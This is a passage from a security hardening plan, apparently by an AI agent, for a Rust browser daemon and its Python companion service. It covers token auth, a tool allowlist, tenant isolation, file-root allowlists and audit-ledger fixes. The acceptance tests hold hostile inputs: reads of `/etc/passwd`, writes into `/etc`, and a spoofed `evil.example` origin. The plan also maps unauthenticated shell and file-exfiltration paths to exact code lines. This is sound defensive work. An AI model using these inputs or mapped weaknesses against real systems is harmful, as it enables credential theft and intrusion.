5. No other arm. Unknown names produce the error instead of execution.

Formally: `|dispatch surface|` goes from `|Σ*|` (every string names a shell command) to `|A_advertised| ≈ 40` enumerated tools + registered skillions. The same order applies to `POST /v1/invoke`: `req.command` must be a member of the advertised tool set (`tools.rs::get_tools()` plus registered `skx_*`); the raw-`execute_command` else-branch (`server.rs:125-127`) is removed for non-operator tokens (an `operator`-scoped token may keep raw access for local scripting — the scope lattice decides, not the code path).

#### H3.4 Predicted outcome

401s on all unauthenticated `/v1/*`; WS upgrades from browser origins refused; unknown MCP tool names return `-32602`; `browser_shell` requires the launch flag; drive-by and cross-process misuse closed on both lanes.

#### H3.5 Feasibility

- **Effort:** auth middleware + startup minting (~120 LOC, `server.rs` + `bin/dosh.rs:399-413`), `SessionSlot.token` + handshake check (~40 LOC, `registry.rs`/`server.rs`), MCP resolution rewrite (~40 LOC, `mcp.rs:414-431`), scope plumbing (~40 LOC). 1.5–2 days.
- **Risk (honest):** **breaking change for every existing REST/WS consumer** — that is the point, but `server.rs:355+` tests, the Python `daemon_client` (`bin/dosh.rs:326-353` attach path), and any scripts must mint/attach tokens. This is the highest-churn hypothesis; the researcher must enumerate the exact call sites.

#### H3.6 Evidence that would prove/disprove

Integration tests: 401 matrix over all `/v1/*` routes; WS upgrade with `Origin: https://evil.example` refused; `tools/call` with `name: "skillion.install"` → `-32602` (today it executes — verified `mcp.rs:424-430`); token-less `/v1/sessions` → 401. Any reachable handler without a token check falsifies H3.

---

### H4 — Python parity: default-deny non-loopback, token-only tenant, upload/download allowlist

**Mechanism.** Mirror the Rust fix in `webresearch/` (the audit's lane-parity requirement; the Python lane is the *companion*, so it must not remain the soft lane):

- **P4.1 Default-deny non-loopback:** in `cli.py` (`serve`, `cli.py:21-27`), if `--host` ∉ {`127.0.0.1`, `::1`, `localhost`} and no `WR_API_TOKEN`/`WR_TENANT_TOKENS` are configured → **refuse to start** (exit 2, honest message: "non-loopback bind requires an API token"). Optional escape hatch `--allow-unauthenticated-lan` that prints a disclosure and starts anyway (never silent).
- **P4.2 Tenant-from-token-only:** delete the `x-tenant-id` trust (`server.py:268-273`). Derivation becomes `tenant(token)`: if token ∈ `tenant_tokens` → its mapped tenant; elif token == `api_token` → `"default"`; else 401 (when tokens configured). Formally: today's derivation `tenant(header, token)` is surjective from any caller onto every tenant (bypass — verified `server.py:268-273`); the fix makes `tenant: Token → TenantID` a function of the token alone, so cross-tenant access reduces to token theft, which the 401 layer addresses.
- **P4.3 Upload allowlist:** `upload`'s `file_path` path (`server.py:654-659` → `session.py:1273-1285`) currently reads *any* file the process can read (`Path(item).is_file()` → base64 into the response — arbitrary-read exfil). Fix: `file_path` entries must resolve under a configured `WR_UPLOAD_ROOT`; check `os.path.realpath(p).startswith(realpath(WR_UPLOAD_ROOT) + os.sep)` AND `p` contains no `..` component pre-resolution; reject with 400 + audit otherwise. TOCTOU note (honest): realpath check + open is racy against symlink swaps; harden with `os.open(p, dir_fd=root_fd, O_NOFOLLOW)` + `fstat` vs `stat` comparison — feasible in pure Python via `os.open` dir-fd support; disclose residual race if not implemented.
- **P4.4 Download dest_dir allowlist:** `dest_dir` (`session.py:798-807` → `download.py:204` `mkstemp(dir=dest_dir …)`) currently allows any directory (verified). Same root-prefix rule under `WR_DOWNLOADS_ROOT`.
- **P4.5 Parity of verdicts:** each deny logs a structured reason (the Python lane has no `skillion_audit` equivalent; a minimal JSONL deny-log keeps parity of *honesty*, if not schema).

**Math (allowlist check):** the accepted-path set shrinks from `Π = {p : is_file(p)}` (all readable files — on a default laptop: `~/.ssh/*`, `~/.aws/*`, browser profiles, `/etc/passwd` …) to `Π' = {p : realpath(p) ⊆ realpath(WR_UPLOAD_ROOT)}`. `|Π|` is machine-scale (10⁵–10⁶ files); `|Π'|` is operator-declared. Exfil entropy available to an attacker drops from "any file" to "files the operator pre-declared shareable" — the control is the *boundary*, and the proof obligation is only that the boundary check has no bypass (symlink escape, `..`, absolute-replacement after realpath — each covered by the realpath+O_NOFOLLOW combination; traversal via `/` inside a *relative* filename is impossible because the joined path still resolves under the root).

**Predicted outcome.** Python lane refuses unauthenticated non-loopback starts; tenant isolation holds under header spoofing; file exfil and directory planting bounded to operator-declared roots; behavior parity with the Rust lane's fail-closed posture.

**Feasibility.** ~120 LOC across `cli.py`/`server.py`/`session.py`/`download.py`; low risk; existing FastAPI tests need auth fixtures (the audit trail shows none exist today — `server.py` has no auth tests to break).

**Evidence to prove/disprove.** Tests: non-loopback start without token exits 2; `x-tenant-id` spoofing gains nothing (response tenant == token's tenant); `upload file_path: "/etc/passwd"` → 400; `dest_dir: "/etc"` → 400. Any accepted out-of-root path falsifies H4.

---

### H5 — Honest-verdict ledger: consent records, timeout verdicts, and the acceptance test

**Mechanism.** The audit ledger becomes the *proof artifact* of the gate lattice: every transition (allow AND deny) writes a verdict row; consent rows are first-class; the currently-failing timeout test becomes the honesty criterion.

- **The reproduced bug.** I ran `cargo test --lib skillion::tests::test_proc_runner_wall_ms_timeout_kills_hanging_child -- --exact` this turn: **FAILED**, panic at `skillion.rs:1421` — `assertion failed: audit.iter().any(|a| a["skillion"] == "hang.test" && a["verdict"] == "error")`. Mechanism (code-verified): the wall-budget branch returns `Err("proc exceeded wall_ms budget…")` from the future (`:1197-1213`), and `drive_async(proc_fut)?` at `:1216` propagates it **before any `record_audit`** — the success path audits `"ok"` (`:1228`), the non-zero-exit path audits `"error"` (`:1221-1226`), but the timeout path writes nothing. A killed child that leaves no ledger row is precisely the "silent skip" the honesty rules ban.
- **Fix:** record `verdict: "timeout_killed"` (or `"error"` with the budget message — pick one; `"timeout_killed"` is more precise) with `caps_used`, partial byte counts, and re-raise. One `record_audit` call before the `?` at `:1216`.
- **Schema additions** (current `skillion_audit`: id, timestamp, skillion_name, runner_kind, origin, caps_used, fuel_used, bytes_out, verdict, error — `shell.rs:173-180`): new table `skillion_consent (name TEXT, artifact_sha256 TEXT, operator TEXT, consented_at REAL, PRIMARY KEY(name, artifact_sha256))`; new audit verdicts `consented_proc`, `denied_proc_unpinned`, `denied_proc_no_consent`, `denied_capability_unknown`, `timeout_killed`; `pin_fingerprint` column on proc verdicts (sha256 of the pin) so a post-rotation ledger reader can tell which trust root judged each run.
- **Per-install consent record** (brief §1c): install writes `installed_proc` with `authenticity`, `pin_fingerprint`, and the consent row's id; removal writes `removed`. The ledger then reconstructs the full state machine history — the researcher's reachability trace (H1.8) reads this table.

**Acceptance test matrix (brief §6, concretized):**

| Test | Lane | Passes when |
|---|---|---|
| `proc_timeout_writes_verdict` (rewrite of `skillion.rs:1404`) | Rust | timeout run leaves a `timeout_killed` row; the current repro becomes green |
| `proc_self_signed_install_refused` | Rust | integrity-only proc install → `denied_proc_unpinned` row + Err (today: succeeds — verified `:441-457` + test at `:1427-1440` asserts the opposite and must flip) |
| `proc_pinned_no_consent_refused` | Rust | pinned sig, no consent row → `denied_proc_no_consent` |
| `proc_gate_via_http_refused` | Rust | `POST /v1/invoke {command:"gate", arguments:{gate:"proc",allowed:true}}` (or console-only type-state) cannot enable; `skillion.run` → `denied_proc_gate` |
| `v1_routes_require_token` | Rust | every `/v1/*` returns 401 without `Authorization` |
| `ws_origin_rejected` | Rust | upgrade with `Origin: https://evil.example` refused before handshake |
| `ws_attach_requires_session_token` | Rust | handshake without per-session token closed |
| `mcp_unknown_tool_refused` | Rust | `tools/call {name:"skillion.install"}` → `-32602` (today: executes — verified `mcp.rs:424-430`) |
| `mcp_browser_shell_requires_flag` | Rust | without `--allow-shell`: consent error; advertised only with flag |
| `argv_no_metacharacter_effects` | Rust | all C1–C9 payloads spawn inert args; no side-effect file/process |
| `py_nonloopback_requires_token` | Python | serve on `0.0.0.0` without `WR_API_TOKEN` exits 2 |
| `py_tenant_header_ignored` | Python | `x-tenant-id` cannot move a token's tenant |
| `py_upload_root_only` | Python | `file_path: "/etc/passwd"` → 400; root-internal path works |
| `py_download_root_only` | Python | `dest_dir: "/etc"` → 400 |

**Predicted outcome.** The failing test turns green *as a verdict-existence check* (the honest criterion — the kill already works, the disclosure didn't); the ledger can answer "was this proc run operator-authorized, by which pin, under which consent" for every row ever written.

**Feasibility.** Timeout fix ~15 LOC; schema ~25 LOC; test matrix ~400 LOC of tests across both lanes; low risk, high review value (the matrix IS the fix contract).

**Evidence to prove/disprove.** Researcher re-runs the currently-failing test pre-fix (expect the failure I reproduced) and post-fix (expect green); greps the ledger after each adversarial sequence from H1.8 and asserts the predicted verdict sequence; any transition without a row falsifies H5.

---

## Rejection candidates

Hypotheses I suspect are weak, and why they still deserve a test pass:

- **R1 — Full OS-level sandboxing (seccomp-bpf / landlock / namespaces) for the proc lane.** The strongest isolation by far, but: seccomp needs libseccomp or hand-rolled BPF (external-dep or unmaintainable asm), landlock is Linux-only, namespaces need root, and the repo targets macOS+Linux home-grown. Suspect: critics will demand it anyway. Worth testing only the *cheap* slice: `pre_exec` `setrlimit(NOFILE, NPROC)` + `setsid` on unix, disclosed as a bound, not a sandbox. If a critic shows a pure-Rust portable seccomp story, this graduates.
- **R2 — Removing the proc runner entirely (amputation).** Mathematically the cleanest fix: `spawn` state deleted, proof trivial. I reject it as the *primary* hypothesis because the architecture deliberately reserves the OS-subprocess capability class (code comments at `:9`, `:1125` describe a designed opt-in), and H1's proof shows confinement is achievable without amputation. Deserves a test pass as the *fallback*: if the ceremony's UX cost (4 CLI commands) proves too heavy in revision, amputation with the same transport auth (H3/H4 stand alone) is the honest degraded mode.
- **R3 — Metacharacter escaping/filtering instead of argv-array.** Provably incomplete (the C1–C9 families are infinite under encoding tricks — `$(printf …)`, unicode, `IFS` abuse); kept in the list only because a reviewer will propose it, and the researcher should have the counterexample table ready rather than argue a priori.
- **R4 — Per-request HMAC signing of commands (mTLS- or capability-style) instead of bearer tokens.** Stronger against token replay/exfil, but heavy for a loopback daemon whose threat model is *any local/adjacent process*, and it complicates the LLM-client story the product exists for. Suspect: right answer for a future multi-host deployment; test only the bearer-vs-HMAC replay question within the current scope (bearer over loopback with 0600 file custody is adequate under A-2).
- **R5 — Making `origins` mandatory non-empty.** Tempting symmetry ("close the empty-origin skip"), but origin scope answers a *different* question (which pages may run this skillion) and the attacker authors the manifest anyway (they'd write `["*"]`). Included only to have the falsification on record: origin checks are not an authorization boundary for installers and must not be load-bearing in the proof (H1 Step 3 concedes this explicitly rather than pretending otherwise).

---

## Verification trail

Every check performed this turn (read, not assumed). Line numbers from the current working tree.

**Rust lane (`dosh-browser-core/src/`):**
1. `skillion.rs:1156-1168` — `tokio::process::Command::new("sh").arg("-c").arg(&artifact_cmd)` with `.env_clear()`, fixed PATH, `kill_on_drop` (the RCE spawn site; brief cited 1162-1166 ✓).
2. `skillion.rs:222-247` — `verify_ed25519_signature_with_pin` match `(pinned_pubkey_hex, sig_opt)`: `(Some,Some)` → pinned_verified/pin_mismatch; `_` → `valid: true, "integrity_only_self_signed"` (brief cited 242-247 ✓).
3. `skillion.rs:880-887` — origin check skipped when `manifest.origins` empty; `"*"` wildcard matches (`o == &cur_origin || o == "*"`).
4. `skillion.rs:900-920` — SHA-256 integrity pin; capability broker `"act" => allow_actions, "net.fetch" => gate_network, _ => true` (default-allow unknown capabilities).
5. `skillion.rs:1125-1147` — proc arm: `!session.gate_proc_allowed` → `denied_proc_gate`; run-time pin re-verify; `.valid`-only authorization check at `:1145`.
6. `session.rs:202`, `:264` — `gate_proc_allowed` field, `Session::new` default `false`.
7. Whole-crate grep `gate_proc_allowed` — production writes: **none**; only `skillion.rs:1407`, `:1428` inside `#[cfg(test)]`.
8. `shell.rs:2181-2209` — `gate` command arms: eval/wasm/net/secret_reveal; `_ => {}` silently ignores unknown gate names (no `proc` arm).
9. `session.rs:165` — `pub struct Session` without serde derives; `shell.rs:1160-1210` `restore` restores checkpoints, not Session objects → no deserialization path into the flag.
10. `shell.rs:2549-2567` — `skillion.install` (attacker manifest_json) / `skillion.run` (`allow_actions` from caller args at `:2563`).
11. `skillion.rs:438-507` — `install_skillion`: proc requires sig present + `.valid`; self-signed passes when pin unset; **no** `record_audit` on install (no consent row anywhere).
12. `skillion.rs:1252-1274` — `fire_skillion_triggers` auto-runs matching skillions (`allow_actions=false`) on `on:page.load`/`on:net.response`.
13. `server.rs:82-92` — router: no auth middleware on any route; `POST /v1/invoke` registered.
14. `server.rs:106-127` — `invoke_command`: `browser_*` → dispatch, else raw `execute_command(&req.command, …)` — unauthenticated full shell.
15. `server.rs:227-228` — `attach_ws` upgrade with no Origin/Host check; `:200-206` handshake names-or-creates session; `:330-350` WS bridge → `execute_command` (brief cited :343 ✓).
16. `mcp.rs:95`, `:368-374` — `browser_shell` advertised + dispatched to `execute_command`; `mcp.rs:414-431` — `_` fallthrough: unknown tool name → prefix check → raw `execute_command(name, …)`.
17. `dispatch.rs:147-153` — `browser_gate` → `execute_command("gate")` (gate command reachable from HTTP/MCP); `dispatch.rs:155-158` — `browser_shell` builds a fresh `ShellStore::new(None)` (store-identity divergence from the daemon store — flagged as design note).
18. `dispatch.rs:165-180` — `_ => Err("unknown tool")` + `test_invoke_unknown_tool` (the in-repo fail-closed pattern to replicate in `mcp.rs`).
19. `registry.rs:29-62` — `SessionSlot` (attachment counter, `created_ms`), `SessionRegistry::create` → `Session::new`; **no lease/fencing exists in registry.rs** (the brief's "lease/fencing story" is not present — only the action-gateway epoch fencing at `shell.rs:3509` exists as an idiom).
20. `session.rs:239-243` — session id = `"sess-{hex(SystemTime nanos)}"` — predictable.
21. `skillion.rs:1184-1216` — timeout branch returns `Err`; `drive_async(proc_fut)?` propagates **without** `record_audit` (success audits `"ok"` at `:1228`, non-zero exit audits `"error"` at `:1221-1226`).
22. **Reproduced test failure (run this turn):** `cargo test --lib skillion::tests::test_proc_runner_wall_ms_timeout_kills_hanging_child -- --exact` → FAILED, panic `skillion.rs:1421`, `assertion failed: audit.iter().any(|a| a["skillion"] == "hang.test" && a["verdict"] == "error")`.
23. `bin/dosh.rs:399-413` — REST server binds `127.0.0.1:{port}` (loopback default; no `--host` flag); `:415+` MCP over stdio; `:316-333` interactive console = stdin.
24. `shell.rs:1727-1736` — `caps {export:"/abs/path"}`: `create_dir_all` + `std::fs::write` at attacker-chosen absolute path (unauthenticated arbitrary file write — live today); `shell.rs:1757-1766` — `screenshot {dest_dir}`: `create_dir_all` + write in attacker-chosen directory. (Related live-surface finding, upgrade to the threat model.)
25. `shell.rs:173-180` — `skillion_audit` schema (id, timestamp, skillion_name, runner_kind, origin, caps_used, fuel_used, bytes_out, verdict, error).
26. `skillion.rs:251-258` — `set_operator_pubkey` exists with **zero** shell/HTTP/MCP callers (the pin has no enrollment ceremony today).

**Python lane (`webresearch/`):**
27. `server.py:238-250` — `api_token = os.environ.get("WR_API_TOKEN", "")` (auth off by default); `:252-258` auth check only `if (api_token or tenant_tokens) and path.startswith("/v1")` (brief cited :259 region ✓).
28. `server.py:268-273` — `x-tenant-id` header directly overrides tenant (tenant bypass ✓).
29. `cli.py:21` — `--host` default `127.0.0.1` but arbitrary values (`0.0.0.0`) accepted; `:26` `--max-live 8`.
30. `server.py:654-659` — `/v1/sessions/{sid}/upload` takes `body.file_path`; `session.py:1273-1285` — `Path(item).is_file()` → `_b64_of_file` (arbitrary local-file read → base64 in response = exfil ✓, brief cited session.py:1274 ✓).
31. `session.py:798-807` → `download.py:192-204` — `dest_dir` flows to `mkstemp(dir=dest_dir or tempfile.gettempdir())` (arbitrary write directory ✓).

**Assumption checks:** `Session` serde (absent — closes injection path), `gate_proc_allowed` setters (absent in production — closes T4 under today's code), `set_operator_pubkey` callers (absent — pin unenrollable by anyone today), registry lease/fencing (absent — token design must not assume it).
